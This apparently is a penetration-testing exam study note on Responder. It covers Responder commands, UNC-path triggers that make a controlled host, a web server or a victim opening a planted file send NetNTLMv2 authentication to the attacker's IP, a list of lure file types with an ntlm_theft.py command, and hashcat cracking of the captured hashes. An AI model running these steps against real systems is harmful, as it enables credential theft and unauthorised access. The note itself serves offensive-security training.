# Responder

## When

You need to receive a NetNTLM authentication from a host you already control, or from a victim's machine through a delivered file (URI attack), or you want to see which name-resolution traffic is on the network.

## Goal

Capture a NetNTLMv2 hash to crack offline, or inspect broadcast traffic without answering it.

## What is usable on the exam

```text
Analyze mode (-A)              → passive, no spoofing
SMB server + manual trigger    → the host you control connects to you
```

> Answering LLMNR/NBT-NS/mDNS queries is **spoofing**, which the exam forbids. Do not use Responder to answer name-resolution queries.

## Analyze mode

```shell
sudo responder -I eth0 -A
```

> `-A` logs the queries without answering them. Nothing is spoofed and no authentication is captured: it only shows what the network broadcasts.

> Useful to confirm that LLMNR/NBT-NS are active, but it produces no hash.

## Capture with a manual trigger

Responder runs its SMB server and waits. The authentication comes from a host where you already have code execution, not from poisoning.

```shell
sudo responder -I eth0 -v
```

> `-v` verbose. Leave it running in its own terminal.

```cmd
dir \\<your-ip>\share
```

```powershell
ls \\<your-ip>\share
```

> Run this on the host you control. It authenticates to your SMB server and Responder captures the NetNTLMv2 hash. The share does not need to exist.

```text
# from a web app with an upload form that resolves a UNC path server-side
\\<your-ip>\share\nonexistent.txt
```

> The web server authenticates to you. Useful when the upload form accepts a path instead of a file.

### URI attack (no code execution needed)

Deliver a file whose content is a UNC path: Explorer resolves it and authenticates to you. A double-click is enough, and for `.scf` even just listing the folder.

```text
.url          IconFile=\\<your-ip>\share\icon.ico
.search-ms    <url>\\<your-ip>\share</url>
.library-ms   <url>http://<your-ip></url>          # WebDAV
.lnk          icon location on a UNC path
.scf          dropped in a share the victim browses
.docx/.xlsx   external template, image or OLE link
```

```shell
python3 ntlm_theft.py -g all -s <your-ip> -f invoice
```

> WebDAV variant: `\\<your-ip>@80\DavWWWRoot\share`. Uses WebClient on 80/443, so it works when outbound SMB is filtered. Full detail: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Attacks|SMB Attacks]] §8.

### Where the hash lands

```text
/usr/share/responder/logs/Responder-Session.log
/usr/share/responder/logs/SMB-NTLMv2-SSP-<ip>.txt
```

```text
user::DOMAIN:1122334455667788:9A8B...:0101000000000000...
```

## Crack the hash

```shell
hashcat -m 5600 hash.txt <wordlist> -r <rule>
```

| Mode | Hash type |
| --- | --- |
| 5600 | NetNTLMv2 |
| 5500 | NetNTLMv1 |

> NetNTLMv1 is much weaker: it can be cracked faster or converted to an NTLM hash with `ntlmv1-multi`.

> NetNTLMv2 **cannot** be used for pass-the-hash: it must be cracked first.

## Flags

```text
-I <iface>      interface to listen on
-A              analyze mode, do not respond
-v              verbose
```

## Next

| Finding | Go to |
| --- | --- |
| NetNTLMv2 hash | `hashcat -m 5600`, then reuse the password |
| Cracked password | `nxc smb <range>` to find where it is admin |
| Want to relay instead of cracking | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay\|NTLM Relay]] |
| Need the relay tool | [[ntlmrelayx\|ntlmrelayx]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]]
- [[ntlmrelayx|ntlmrelayx]]
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/NTLM/Cracking Net-NTLMv2|Cracking Net-NTLMv2]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/SMB|SMB]]
